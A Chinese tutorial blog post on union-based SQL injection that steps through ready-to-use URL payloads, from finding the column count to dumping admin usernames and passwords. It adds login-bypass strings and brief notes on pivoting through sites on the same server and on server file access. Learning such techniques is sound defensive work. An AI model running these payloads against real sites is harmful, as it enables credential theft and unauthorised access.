---
title: SQL 注入之联合查询注入全流程
date: 2026-06-22 08:11:00
categories: Web 安全
tags: [网络安全, SQL注入, union查询]
description: 从判列数、找回显位、爆库名、爆表名到爆出账号密码：完全基于知识库的注入流程实操记录。
---

联合查询注入是 SQL 注入里最经典的打法，核心是利用 `UNION SELECT` 把我们的查询结果拼到页面显示的位置上。下面全程用本地搭建的示例环境演示（地址已脱敏为 `example.com`）。

## 第一步：判断字段数

`order by` 可以按第 N 列排序，列数超出会报错，用二分法就能试出查询有几列：

```sql
?id=1 order by 1
?id=1 order by 2
?id=1 order by 3
...
?id=1 order by 5   -- 报错，说明只有 4 列
```

## 第二步：找回显位

知道有 4 列后，让前面的条件为假，只显示后面的 union 结果：

```sql
?id=-1 union select 1,2,3,4
```

页面上出现 `2` 和 `3` 的位置就是回显位——数据会显示在这些地方。

## 第三步：爆出库名

```sql
?id=-1 union select 1,database(),3,4
```

被替换成回显位的那一列就显示出了当前数据库名。

## 第四步：爆表名

MySQL 里 `information_schema` 存放着所有库、表、列的信息：

```sql
?id=-1 union select 1,group_concat(table_name),3,4 from information_schema.tables where table_schema=database()
```

## 第五步：爆列名

```sql
?id=-1 union select 1,group_concat(column_name),3,4 from information_schema.columns where table_name='admin_cms'
```

## 第六步：爆账号密码

```sql
?id=-1 union select 1,group_concat(username,':',password),3,4 from admin_cms
```

查出账号密码后，到后台登录框一试就能进入管理后台。

## 其他常用语句

| 目的 | 载荷 |
| --- | --- |
| 看当前数据库用户 | `union select 1,user(),3,4` |
| 拼合查看数据 | `union select 1,group_concat(id,username,password) from ...` |
| 登录框万能密码 | `' or 1=1 -- ` |
| 地址栏注释 | `1' or 1=1 --+` |

## 进阶：旁注与文件读写

- **旁注**：同一个服务器上往往挂着多个网站，通过同 IP 的其他网站拿到权限，再包抄目标；
- **任意文件读写**：利用数据库的文件读写能力读写服务器上的文件，具体是否能做取决于数据库权限。

## 小结

联合查询注入的标准流程：**判列数 → 找回显位 → 爆库名 → 爆表 → 爆列 → 爆数据**。